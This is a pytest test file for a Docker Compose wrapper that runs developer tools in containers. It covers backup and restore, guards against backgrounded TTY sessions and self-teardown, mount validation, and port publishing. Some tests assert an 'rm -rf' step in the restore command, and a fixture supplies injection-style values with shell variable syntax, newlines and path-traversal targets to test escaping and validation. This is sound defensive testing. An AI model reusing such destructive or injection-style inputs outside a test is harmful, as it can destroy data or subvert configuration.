    def test_failed_backup(self, mock_run: MagicMock) -> None:
        mock_run.return_value = MagicMock(returncode=1, stdout="", stderr="error msg")
        result = backup_volume("djinn-test", Path("/tmp/staging"))
        assert not result.success
        assert result.stderr == "error msg"


class TestRestoreVolume:
    """Tests for restore_volume."""

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_successful_restore(self, mock_run: MagicMock, tmp_path: Path) -> None:
        (tmp_path / "djinn-opencode-data.tar.gz").touch()
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        result = restore_volume("djinn-opencode-data", tmp_path)
        assert result.success
        assert result.returncode == 0

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_restore_command_clears_data(self, mock_run: MagicMock, tmp_path: Path) -> None:
        (tmp_path / "djinn-opencode-data.tar.gz").touch()
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        restore_volume("djinn-opencode-data", tmp_path)
        args = mock_run.call_args[0][0]
        # Should use sh -c with rm -rf before tar extract
        assert "sh" in args
        assert "-c" in args
        shell_cmd = args[args.index("-c") + 1]
        assert "rm -rf" in shell_cmd
        assert "tar xzf" in shell_cmd

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_failed_restore(self, mock_run: MagicMock, tmp_path: Path) -> None:
        (tmp_path / "djinn-test.tar.gz").touch()
        mock_run.return_value = MagicMock(returncode=1, stdout="", stderr="restore error")
        result = restore_volume("djinn-test", tmp_path)
        assert not result.success
        assert result.stderr == "restore error"

    def test_returns_error_when_archive_missing(self, tmp_path: Path) -> None:
        result = restore_volume("nonexistent", tmp_path)
        assert not result.success
        assert "Archive not found" in result.stderr


class TestBackgroundProcessGroupGuard:
    """``djinn start ... &`` must fail fast instead of storming the container.

    A backgrounded TTY-attached compose client turns every terminal-attribute
    call into SIGTTOU. Container PID 1 survives those — namespace init discards a
    signal it has no handler for — but the storm costs host load and overflows
    Docker's event ring buffer, erasing the diagnostic record. Whether it also ends
    the container was never established. The guard refuses that shape.
    """

    @staticmethod
    def _without_runtime_mounts(monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(docker_mod, "get_shell_mount_args", _empty_mount_args)

    @staticmethod
    def _stdin_state(
        monkeypatch: pytest.MonkeyPatch,
        *,
        isatty: bool,
        foreground: bool = True,
        no_controlling_terminal: bool = False,
        tty_fds: frozenset[int] | None = None,
    ) -> None:
        """Drive all three standard streams.

        ``tty_fds`` overrides ``isatty`` per descriptor (0=stdin, 1=stdout,
        2=stderr) so the streams can disagree — which is the whole point, because
        Compose picks its TTY from stdout while the storm needs any terminal.
        """

        class _Stream:
            def __init__(self, fd: int) -> None:
                self._fd = fd

            def fileno(self) -> int:
                return self._fd

            def isatty(self) -> bool:
                # `_host_terminal_width()` asks the stream directly, not os.isatty.
                return _isatty(self._fd)

        def _tcgetpgrp(_fd: int) -> int:
            if no_controlling_terminal:
                raise OSError("no controlling terminal")
            return 4242 if foreground else 9999

        def _isatty(fd: int) -> bool:
            return isatty if tty_fds is None else fd in tty_fds

        def _getpgrp() -> int:
            return 4242

        monkeypatch.setattr(docker_mod.sys, "stdin", _Stream(0))
        monkeypatch.setattr(docker_mod.sys, "stdout", _Stream(1))
        monkeypatch.setattr(docker_mod.sys, "stderr", _Stream(2))
        monkeypatch.setattr(docker_mod.os, "isatty", _isatty)
        monkeypatch.setattr(docker_mod.os, "getpgrp", _getpgrp)
        monkeypatch.setattr(docker_mod.os, "tcgetpgrp", _tcgetpgrp)

    def test_detects_background_process_group(self, monkeypatch: pytest.MonkeyPatch) -> None:
        self._stdin_state(monkeypatch, isatty=True, foreground=False)
        assert is_background_process_group()

    def test_accepts_foreground_process_group(self, monkeypatch: pytest.MonkeyPatch) -> None:
        self._stdin_state(monkeypatch, isatty=True, foreground=True)
        assert not is_background_process_group()

    def test_detects_background_when_only_stdout_is_a_terminal(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """`djinn start < /dev/null &` — the shape a stdin-only guard waves through.

        Compose selects TTY allocation from the *client's stdout*, so redirecting
        only stdin still yields a terminal, a background process group, and the
        storm. The entrypoint's no-TTY fallback does not help here: a TTY exists.
        """
        self._stdin_state(monkeypatch, isatty=True, foreground=False, tty_fds=frozenset({1, 2}))
        assert is_background_process_group()

    def test_allows_a_background_start_with_stdout_redirected(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """`djinn start > log &` is safe and must not be refused.

        Compose derives `noTty` from stdout alone, so a redirected stdout means no
        TTY is allocated and nothing calls tcsetattr — whatever stdin and stderr
        are attached to. Refusing this would block a working shape, and the
        entrypoint's no-TTY branch already covers the container side of it.
        """
        self._stdin_state(monkeypatch, isatty=True, foreground=False, tty_fds=frozenset({0, 2}))
        assert not is_background_process_group()

    def test_ignores_non_tty_streams(self, monkeypatch: pytest.MonkeyPatch) -> None:
        """`< /dev/null > log 2>&1` leaves no terminal at all, so nothing can storm."""
        self._stdin_state(monkeypatch, isatty=False, foreground=False)
        assert not is_background_process_group()

    def test_ignores_missing_controlling_terminal(self, monkeypatch: pytest.MonkeyPatch) -> None:
        """`setsid` leaves no controlling terminal, so the kernel raises no SIGTTOU."""
        self._stdin_state(monkeypatch, isatty=True, no_controlling_terminal=True)
        assert not is_background_process_group()

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_interactive_run_refuses_from_background(
        self,
        mock_run: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        self._stdin_state(monkeypatch, isatty=True, foreground=False)

        result = compose_run(mock_app_config, ContainerOptions(), interactive=True)

        assert result.returncode == 1
        assert "SIGTTOU" in result.stderr
        assert "--detach" in result.stderr
        mock_run.assert_not_called()

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_headless_run_is_unaffected(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """Headless runs pass ``-T``, allocate no TTY, and need no guard."""
        self._without_runtime_mounts(monkeypatch)
        self._stdin_state(monkeypatch, isatty=True, foreground=False)
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")

        compose_run(mock_app_config, ContainerOptions(), command="echo", interactive=False)

        mock_run.assert_called_once()


class TestSelfTeardownGuard:
    """`compose down` must never reap the container it is running inside.

    The docker socket is mounted, so any process in the container can do this to
    itself. It is not hypothetical: a mutation test that disabled an unrelated
    guard let `clean_all` through to a real teardown, and `compose down` selects
    by the project name pinned in docker-compose.yml — so it killed the live
    session from a throwaway copy of the repo.
    """

    @staticmethod
    def _inside(monkeypatch: pytest.MonkeyPatch, *, dockerenv: bool, hostname: str) -> None:
        monkeypatch.setattr(docker_mod.Path, "exists", lambda self: dockerenv)
        monkeypatch.setattr(docker_mod.socket, "gethostname", lambda: hostname)

    def test_detects_its_own_container(self, monkeypatch: pytest.MonkeyPatch) -> None:
        self._inside(monkeypatch, dockerenv=True, hostname="djinn")
        assert docker_mod.is_own_container("djinn")

    def test_ignores_a_different_container(self, monkeypatch: pytest.MonkeyPatch) -> None:
        self._inside(monkeypatch, dockerenv=True, hostname="some-other-box")
        assert not docker_mod.is_own_container("djinn")

    def test_ignores_the_host(self, monkeypatch: pytest.MonkeyPatch) -> None:
        """No /.dockerenv means we are on the host, where teardown is the point."""
        self._inside(monkeypatch, dockerenv=False, hostname="djinn")
        assert not docker_mod.is_own_container("djinn")

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_compose_down_refuses_from_inside(
        self, mock_run: MagicMock, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(docker_mod, "is_own_container", lambda _name: True)

        result = compose_down()

        assert result.returncode == 1
        assert "Refusing to tear down" in result.stderr
        assert "djinn clean" in result.stderr
        mock_run.assert_not_called()


class TestVolumeSpecsFromMountArgs:
    """``up`` takes no ``-v`` flags, so specs are lifted out of the run-style args."""

    def test_extracts_specs_after_volume_flags(self) -> None:
        assert docker_mod._volume_specs_from_mount_args(["-v", "/a:/b", "-v", "/c:/d:ro"]) == [
            "/a:/b",
            "/c:/d:ro",
        ]

    def test_ignores_unrelated_arguments(self) -> None:
        assert docker_mod._volume_specs_from_mount_args(["--rm", "-e", "X=1"]) == []

    def test_ignores_volume_flag_without_specification(self) -> None:
        assert docker_mod._volume_specs_from_mount_args(["-v"]) == []

    def test_extracts_env_pairs(self) -> None:
        assert docker_mod._env_pairs_from_mount_args(
            ["-v", "/a:/b", "-e", "PULSE_SERVER=unix:/run/pulse", "-e", "EMPTY="]
        ) == {"PULSE_SERVER": "unix:/run/pulse", "EMPTY": ""}

    def test_env_pairs_ignore_unrelated_arguments(self) -> None:
        assert docker_mod._env_pairs_from_mount_args(["-v", "/a:/b", "--rm"]) == {}


class TestComposeUpDetached:
    """Detached start uses ``up -d``, leaving no TTY client to be backgrounded."""

    @staticmethod
    def _without_runtime_mounts(monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(docker_mod, "get_shell_mount_args", _empty_mount_args)

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_issues_up_detached_for_the_service(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")

        compose_up_detached(mock_app_config, ContainerOptions())

        cmd = mock_run.call_args.args[0]
        assert cmd[:2] == [docker_mod.DOCKER_EXECUTABLE, "compose"]
        assert cmd[-3:] == ["up", "-d", "dev"]

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_hands_dynamic_mounts_over_as_an_override_file(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        tmp_path: Path,
        generated_overrides: Callable[..., list[Path]],
        djinn_named_project_root: Path,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = djinn_named_project_root
        payload: dict[str, object] = {}
        seen_paths: list[Path] = []

        def _read_override(cmd: list[str], **_kwargs: object) -> MagicMock:
            (override,) = generated_overrides(cmd, "djinn-detach-")
            seen_paths.append(override)
            payload.update(json.loads(override.read_text()))
            return MagicMock(returncode=0, stdout="", stderr="")

        mock_run.side_effect = _read_override
        options = ContainerOptions(
            mounts=(ContainerMount(tmp_path, Path("/work"), read_only=True),)
        )

        compose_up_detached(mock_app_config, options)

        service = payload["services"]["dev"]  # type: ignore[index]
        assert service["volumes"] == [f"{tmp_path}:/work:ro"]
        assert service["working_dir"] == "/work"
        # The override is Compose's only view of these mounts; it must not outlive the call.
        assert not seen_paths[0].exists()

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_empty_declarations_still_use_a_scoped_override(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        generated_overrides: Callable[..., list[Path]],
        djinn_named_project_root: Path,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = djinn_named_project_root
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")

        compose_up_detached(mock_app_config, ContainerOptions())

        cmd = mock_run.call_args.args[0]
        (override,) = generated_overrides(cmd, "djinn-detach-")
        assert not override.exists()

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_rejects_a_colliding_mount_like_the_foreground_path(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """Both paths must refuse the same mounts — a divergence is silent damage.

        Without this the detached path would happily bind over `/home/dev/.claude`
        (or `/proc`) while the identical foreground invocation refuses.
        """
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = Path("/project")
        options = ContainerOptions(
            mounts=(ContainerMount(Path("/host/data"), Path("/home/dev/.claude")),)
        )

        with pytest.raises(MountCollisionError):
            compose_up_detached(mock_app_config, options)

        mock_run.assert_not_called()

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_carries_the_zone_overlays_like_the_foreground_path(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        generated_overrides: Callable[..., list[Path]],
        djinn_named_project_root: Path,
    ) -> None:
        """Detached startup mounts assigned overlays just like foreground startup."""
        self._without_runtime_mounts(monkeypatch)
        zones_file = mock_app_config.config_root.parent / "zones.toml"
        monkeypatch.setattr(zones_mod, "ZONES_FILE", zones_file)
        mock_root.return_value = djinn_named_project_root
        shared_source = Path(f"{mock_app_config.config_root}.shared") / "claude" / "projects"
        shared_source.mkdir(parents=True)
        local_source = Path(f"{mock_app_config.config_root}.local") / "claude" / "jobs"
        local_source.mkdir(parents=True)
        sqlite_source = Path(f"{mock_app_config.config_root}.local") / "codex" / "sqlite"
        sqlite_source.mkdir(parents=True)
        payload: dict[str, object] = {}

        def _read_override(cmd: list[str], **_kwargs: object) -> MagicMock:
            (override,) = generated_overrides(cmd, "djinn-detach-")
            payload.update(json.loads(override.read_text()))
            return MagicMock(returncode=0, stdout="", stderr="")

        mock_run.side_effect = _read_override

        compose_up_detached(mock_app_config, ContainerOptions())

        service = payload["services"]["dev"]  # type: ignore[index]
        assert f"{shared_source}:/home/dev/.claude/projects" in service["volumes"]
        assert f"{local_source}:/home/dev/.claude/jobs" in service["volumes"]
        assert f"{sqlite_source}:/home/dev/.codex/sqlite" in service["volumes"]

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_carries_the_firewall_flag_through_compose_interpolation(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """``up`` has no ``-e``, so ENABLE_FIREWALL must ride the host environment."""
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")

        compose_up_detached(mock_app_config, ContainerOptions(firewall_enabled=True))

        assert mock_run.call_args.kwargs["env"]["ENABLE_FIREWALL"] == "true"

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_marks_the_container_as_detached(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """The entrypoint needs to know nobody will use PID 1's shell.

        Rides the same compose interpolation as ENABLE_FIREWALL rather than the
        mount override, so the override stays purely about mounts.
        """
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")

        compose_up_detached(mock_app_config, ContainerOptions())

        assert mock_run.call_args.kwargs["env"]["DJINN_DETACHED"] == "true"


class TestRunningContainerProbeFailure:
    """A failed probe must stay distinguishable from 'no containers running'.

    `_guard_no_containers_running` refuses on ``None`` and proceeds on ``[]``, so
    collapsing the two would allow backup/restore while a live container may
    still be using the managed data.
    """

    def test_a_failed_docker_call_yields_none_not_an_empty_list(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        def failing_run(*_args: object, **_kwargs: object) -> subprocess.CompletedProcess[str]:
            return subprocess.CompletedProcess(args=[], returncode=1, stdout="", stderr="boom")

        monkeypatch.setattr(docker_mod.subprocess, "run", failing_run)

        assert docker_mod.get_running_containers() is None

    def test_a_missing_docker_binary_yields_none_not_an_empty_list(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        def missing_binary(*_args: object, **_kwargs: object) -> subprocess.CompletedProcess[str]:
            raise FileNotFoundError

        monkeypatch.setattr(docker_mod.subprocess, "run", missing_binary)

        assert docker_mod.get_running_containers() is None

    def test_a_successful_call_with_no_output_yields_an_empty_list(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        def empty_run(*_args: object, **_kwargs: object) -> subprocess.CompletedProcess[str]:
            return subprocess.CompletedProcess(args=[], returncode=0, stdout="", stderr="")

        monkeypatch.setattr(docker_mod.subprocess, "run", empty_run)

        assert docker_mod.get_running_containers() == []


@pytest.fixture
def declared_creator(tmp_path, monkeypatch, djinn_named_project_root):
    from djinn_in_a_box.config.models import AppConfig
    from djinn_in_a_box.core import docker

    monkeypatch.setattr(docker, "get_project_root", lambda: djinn_named_project_root)
    source = tmp_path / "archive$disk"
    source.mkdir()
    (source / ".ready").touch()
    monkeypatch.delenv("CDP_HOST", raising=False)
    config = AppConfig(
        code_dir=tmp_path,
        mounts={
            "archive.disk": {"source": str(source), "target": "/archive$disk", "marker": ".ready"},
            "worker": {"volume": True, "target": "/worker\n space$cash", "backup": "none"},
        },
        environment={"CDP_HOST": "$HOST ${HOST:-fallback}\n[brackets]", "EMPTY": ""},
    )
    for name in (
        "get_shell_mount_args",
        "get_sops_age_key_mount_args",
    ):
        monkeypatch.setattr(docker, name, lambda *args: [])
    monkeypatch.setattr(docker, "_zone_overlay_mount_args_and_targets", lambda *args: ([], ()))
    monkeypatch.setattr(docker, "is_background_process_group", lambda: False)
    return config


def _call_declared_creator(kind, config, options=None, **kwargs):
    from djinn_in_a_box.core import docker

    options = options or ContainerOptions()
    if kind == "detached":
        return docker.compose_up_detached(config, options, **kwargs)
    return docker.compose_run(config, options, interactive=kind == "interactive", **kwargs)


@pytest.mark.parametrize(
    "outer, target, expected",
    [
        ("/home/dev/workspace", "/home/dev/workspace/data", True),
        ("/review", "/review/data", True),
        ("/home/dev/mount/tools", "/home/dev/mount/tools/data", True),
        ("/var/run/review", "/run/review/data", True),
        ("/run/review", "/var/run/review/data", True),
        ("/home/dev/.config/claude/review", "/home/dev/.claude/review/data", True),
        ("/home/dev/.claude/review", "/home/dev/.config/claude/review/data", True),
        ("//review//old/../", "/review/data", True),
        ("/review", "//review//old/../data/", True),
        ("/review", "/review/old/../", False),
        ("/home/dev/workspace", "/home/dev/workspace2/data", False),
        ("/review", "/review/../elsewhere/data", False),
        ("/review", "/proc/x", False),
    ],
)
def test_nested_declarations_boundaries(tmp_path, outer, target, expected):
    result = docker_mod.nested_declarations(
        [("data", target)],
        (ContainerMount(tmp_path, Path(outer)),),
    )
    assert bool(result) is expected
    if expected:
        assert result == (
            docker_mod.NestedDeclaration(
                "data",
                docker_mod._normalize_mount_target(target),
                docker_mod._normalize_mount_target(outer),
            ),
        )


def test_nested_declarations_keep_input_order_and_ignore_invalid(tmp_path):
    targets = [("second", "/review/b"), ("bad", "/proc/x"), ("first", "/review/a")]
    mounts = (ContainerMount(tmp_path, Path("/review")),)
    assert [entry.name for entry in docker_mod.nested_declarations(iter(targets), mounts)] == [
        "second",
        "first",
    ]
    assert docker_mod.nested_declarations(targets, ()) == ()
    assert docker_mod.nested_declarations(targets, (*mounts, *mounts)) == (
        docker_mod.NestedDeclaration("second", Path("/review/b"), Path("/review")),
        docker_mod.NestedDeclaration("first", Path("/review/a"), Path("/review")),
    )


def test_nested_declarations_below_second_distinct_invocation_bind(tmp_path):
    mounts = (
        ContainerMount(tmp_path / "first", Path("/first")),
        ContainerMount(tmp_path / "review", Path("/review")),
    )
    assert docker_mod.nested_declarations(
        [("bind", "/review/bind"), ("control", "/elsewhere"), ("volume", "/review/data")],
        mounts,
    ) == (
        docker_mod.NestedDeclaration("bind", Path("/review/bind"), Path("/review")),
        docker_mod.NestedDeclaration("volume", Path("/review/data"), Path("/review")),
    )


@pytest.mark.parametrize("targets", list(permutations(("/review", "/unrelated", "/review/child"))))
def test_three_invocation_mounts_refuse_nesting_in_every_order(tmp_path, mock_app_config, targets):
    mounts = tuple(
        ContainerMount(tmp_path / str(index), Path(target)) for index, target in enumerate(targets)
    )
    with pytest.raises(MountCollisionError) as exc:
        validate_container_mounts(mounts, mock_app_config, DockerMode.NONE)
    message = str(exc.value)
    for target in ("/review", "/review/child"):
        assert f"{tmp_path / str(targets.index(target))} -> {target}" in message
    if targets.index("/review") < targets.index("/review/child"):
        assert "root-owned directory" in message
        assert "choose a target outside /review" in message
    else:
        assert "conflicts with mount" in message
        assert "conflict path: /review/child" in message


@pytest.mark.parametrize("reverse", [False, True])
@pytest.mark.parametrize("read_only", [False, True], ids=["rw", "ro"])
@pytest.mark.parametrize(
    "outer, inner",
    [
        ("/home/dev/workspace", "/home/dev/workspace/sub"),
        ("/review", "/review/sub"),
        ("//review//old/../", "/review/sub"),
        ("/review", "//review//old/../sub/"),
        ("/var/run/review", "/run/review/sub"),
        ("/run/review", "/var/run/review/sub"),
        ("/home/dev/.config/claude/review", "/home/dev/.claude/review/sub"),
        ("/home/dev/.claude/review", "/home/dev/.config/claude/review/sub"),
    ],
)
def test_nested_invocation_mounts_refused(
    tmp_path,
    mock_app_config,
    outer,
    inner,
    reverse,
    read_only,
):
    mounts = (
        ContainerMount(tmp_path / "outer", Path(outer)),
        ContainerMount(tmp_path / "inner", Path(inner), read_only),
    )
    with pytest.raises(MountCollisionError) as exc:
        validate_container_mounts(
            mounts[::-1] if reverse else mounts,
            mock_app_config,
            DockerMode.NONE,
        )
    message = str(exc.value)
    if docker_mod._normalize_mount_target(outer).is_relative_to(Path("/home/dev/.claude")):
        assert "inside host bind /home/dev/.claude;" in message
        assert "root-owned directory" in message
        return
    assert str(tmp_path / "outer") in message and str(tmp_path / "inner") in message
    assert str(docker_mod._normalize_mount_target(outer)) in message
    assert str(docker_mod._normalize_mount_target(inner)) in message
    if reverse:
        assert "conflicts with mount" in message and "conflict path:" in message
    else:
        assert "Docker would create the inner mount point as a root-owned directory" in message
        assert "inside the outer mount's host directory" in message
        assert f"choose a target outside {docker_mod._normalize_mount_target(outer)}" in message


@pytest.mark.parametrize("target", ["/review/other", "/review/data/../"])
def test_invocation_siblings_and_equal_targets(tmp_path, mock_app_config, target):
    mounts = (ContainerMount(tmp_path, Path("/review")), ContainerMount(tmp_path, Path(target)))
    if target == "/review/other":
        validate_container_mounts(
            (ContainerMount(tmp_path, Path("/review/sibling")), mounts[1]),
            mock_app_config,
            DockerMode.NONE,
        )
    else:
        with pytest.raises(MountCollisionError, match="conflicts with mount.*conflict path"):
            validate_container_mounts(mounts, mock_app_config, DockerMode.NONE)


@pytest.mark.parametrize("kind", ["interactive", "headless", "detached"])
@pytest.mark.parametrize("form", ["here", "explicit", "derived", "normalized", "second", "none"])
def test_nested_declarations_filtered_on_every_creator(
    tmp_path,
    monkeypatch,
    declared_creator,
    generated_overrides,
    kind,
    form,
):
    outer = {
        "here": "/home/dev/workspace",
        "explicit": "/review",
        "derived": "/home/dev/mount/tools",
        "normalized": "/home/dev/workspace",
        "second": "/review",
        "none": "/home/dev/workspace",
    }[form]
    raw_bind = f"//{outer.lstrip('/')}//old/../bind/" if form == "normalized" else f"{outer}/bind"
    config = AppConfig.model_validate(
        {
            **declared_creator.model_dump(),
            "mounts": {
                "archive.disk": {"source": str(tmp_path / "archive$disk"), "target": raw_bind},
                "worker": {"volume": True, "target": f"{outer}/data", "backup": "none"},
                "control": {
                    "source": str(tmp_path),
                    "target": "/home/dev/workspace2",
                    "read_only": True,
                },
                "kept": {"volume": True, "target": "/kept", "backup": "none"},
            },
        }
    )
    payloads = []

    def capture(cmd, **kwargs):
        if kwargs.get("capture_output"):
            assert kwargs["stdin"] is subprocess.DEVNULL
        (override,) = generated_overrides(cmd)
        payloads.append(json.loads(override.read_text()))
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(docker_mod.subprocess, "run", capture)
    mounts = () if form == "none" else (ContainerMount(tmp_path, Path(outer)),)
    if form == "second":
        mounts = (ContainerMount(tmp_path, Path("/first")), *mounts)
    assert _call_declared_creator(kind, config, ContainerOptions(mounts=mounts)).success
    fragment = payloads[0]
    service = fragment["services"]["dev"]
    delivered = [entry for entry in service["volumes"] if isinstance(entry, dict)]
    expected_targets = {"/home/dev/workspace2", "/kept"}
    if form == "none":
        expected_targets.update((f"{outer}/bind", f"{outer}/data"))
    assert {entry["target"] for entry in delivered} == expected_targets
    assert next(entry for entry in delivered if entry["target"] == "/home/dev/workspace2") == {
        "type": "bind",
        "source": str(tmp_path),
        "target": "/home/dev/workspace2",
        "read_only": True,
        "bind": {"create_host_path": False},
    }
    assert set(fragment["volumes"]) == (
        {"djinn-kept", "djinn-worker"} if form == "none" else {"djinn-kept"}
    )
    assert json.loads(service["environment"]["DJINN_DECLARED_VOLUME_TARGETS"]) == (
        [f"{outer}/data", "/kept"] if form == "none" else ["/kept"]
    )
    assert set(config.mounts) == {"archive.disk", "worker", "control", "kept"}


@pytest.mark.parametrize("kind", ["interactive", "headless", "detached"])
@pytest.mark.parametrize("cause", ["marker", "overlap", "missing"])
def test_left_out_declarations_still_validated(
    tmp_path,
    monkeypatch,
    declared_creator,
    kind,
    cause,
):
    from djinn_in_a_box.core.exceptions import DeclarationSpecificationError

    entry = {"source": str(tmp_path), "target": "/review/data"}
    if cause == "marker":
        entry["marker"] = ".missing"
    elif cause == "missing":
        entry["source"] = str(tmp_path / "missing")
    mounts = {"bad": entry}
    if cause == "overlap":
        mounts["inner"] = {"source": str(tmp_path), "target": "/review/data/inner"}
    config = AppConfig.model_validate({**declared_creator.model_dump(), "mounts": mounts})
    creation, allocation = MagicMock(), MagicMock()
    monkeypatch.setattr(docker_mod.subprocess, "run", creation)
    monkeypatch.setattr(docker_mod.tempfile, "mkstemp", allocation)
    with pytest.raises(DeclarationSpecificationError, match="Declared mount 'bad'"):
        _call_declared_creator(
            kind,
            config,
            ContainerOptions(mounts=(ContainerMount(tmp_path, Path("/review")),)),
        )
    creation.assert_not_called()
    allocation.assert_not_called()


@pytest.mark.parametrize("port", [None, 49381], ids=["default", "configured"])
def test_detached_override_publishes_opencode_on_loopback_only(
    monkeypatch,
    declared_creator,
    generated_overrides,
    port,
):
    config = declared_creator
    if port is not None:
        config = AppConfig.model_validate(
            {
                **config.model_dump(),
                "serve": {"opencode_host_port": port},
            }
        )
    payloads = []

    def capture(cmd, **kwargs):
        assert kwargs["stdin"] is subprocess.DEVNULL
        (override,) = generated_overrides(cmd)
        payloads.append(json.loads(override.read_text()))
        return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")

    monkeypatch.setattr(docker_mod.subprocess, "run", capture)
    result = compose_up_detached(config, ContainerOptions())

    assert result.success
    assert len(payloads) == 1
    assert payloads[0]["services"]["dev"]["ports"] == [
        {
            "target": 4096,
            "published": str(port if port is not None else 49380),
            "host_ip": "127.0.0.1",
            "protocol": "tcp",
        }
    ]


def test_override_for_helper_service_has_no_ports(
    monkeypatch,
    declared_creator,
    generated_overrides,
):
    payloads = []

    def capture(cmd, **kwargs):
        assert kwargs["stdin"] is subprocess.DEVNULL
        (override,) = generated_overrides(cmd)
        payloads.append(json.loads(override.read_text()))
        return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")

    monkeypatch.setattr(docker_mod.subprocess, "run", capture)
    result = compose_up_detached(declared_creator, ContainerOptions(), service="hostctl")

    assert result.success
    assert len(payloads) == 1
    assert set(payloads[0]["services"]) == {"hostctl"}
    assert "ports" not in payloads[0]["services"]["hostctl"]


@pytest.mark.parametrize("interactive", [True, False], ids=["interactive", "headless"])
def test_compose_run_has_no_published_ports(
    monkeypatch,
    declared_creator,
    generated_overrides,
    interactive,
    compose_yaml_loader,
):
    commands, payloads = [], []

    def capture(cmd, **kwargs):
        if kwargs.get("capture_output"):
            assert kwargs["stdin"] is subprocess.DEVNULL
        commands.append(cmd)
        (override,) = generated_overrides(cmd)
        payloads.append(json.loads(override.read_text()))
        return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")

    monkeypatch.setattr(docker_mod.subprocess, "run", capture)
    result = compose_run(declared_creator, ContainerOptions(), interactive=interactive)

    assert result.success
    assert len(payloads) == 1
    assert all("ports" not in service for service in payloads[0]["services"].values())
    run_args = commands[0][commands[0].index("run") + 1 :]
    assert not {"-p", "--publish", "--service-ports"}.intersection(run_args)
    root = Path(__file__).resolve().parents[1]
    for path in root.glob("docker-compose*.yml"):
        services = yaml.load(path.read_text(), Loader=compose_yaml_loader)["services"]
        assert all("ports" not in service for service in services.values())


@pytest.mark.parametrize("kind", ["interactive", "headless", "detached"])
@pytest.mark.parametrize("mode", [DockerMode.NONE, DockerMode.DIRECT])
@pytest.mark.parametrize("read_only", [True, False, None], ids=["ro", "rw", "default"])
def test_declared_entries_on_every_creator(
    tmp_path,
    monkeypatch,
    declared_creator,
    generated_overrides,
    kind,
    mode,
    read_only,
):
    from djinn_in_a_box.core import docker

    if read_only is not None:
        mounts = declared_creator.model_dump()["mounts"]
        mounts["archive.disk"]["read_only"] = read_only
        declared_creator = AppConfig.model_validate(
            {
                **declared_creator.model_dump(),
                "mounts": mounts,
            }
        )
    payloads, commands = [], []

    def capture(cmd, **kwargs):
        if kwargs.get("capture_output"):
            assert kwargs["stdin"] is subprocess.DEVNULL
        (override,) = generated_overrides(cmd)
        last_compose_file = max(i for i, arg in enumerate(cmd[:-1]) if arg == "-f")
        assert cmd[last_compose_file + 1] == str(override)
        payloads.append(json.loads(override.read_text()))
        commands.append((cmd, kwargs))
        return MagicMock(returncode=0, stdout="", stderr="")

    monkeypatch.setattr(docker.subprocess, "run", capture)
    invocation = ContainerMount(tmp_path, Path("/invocation"))
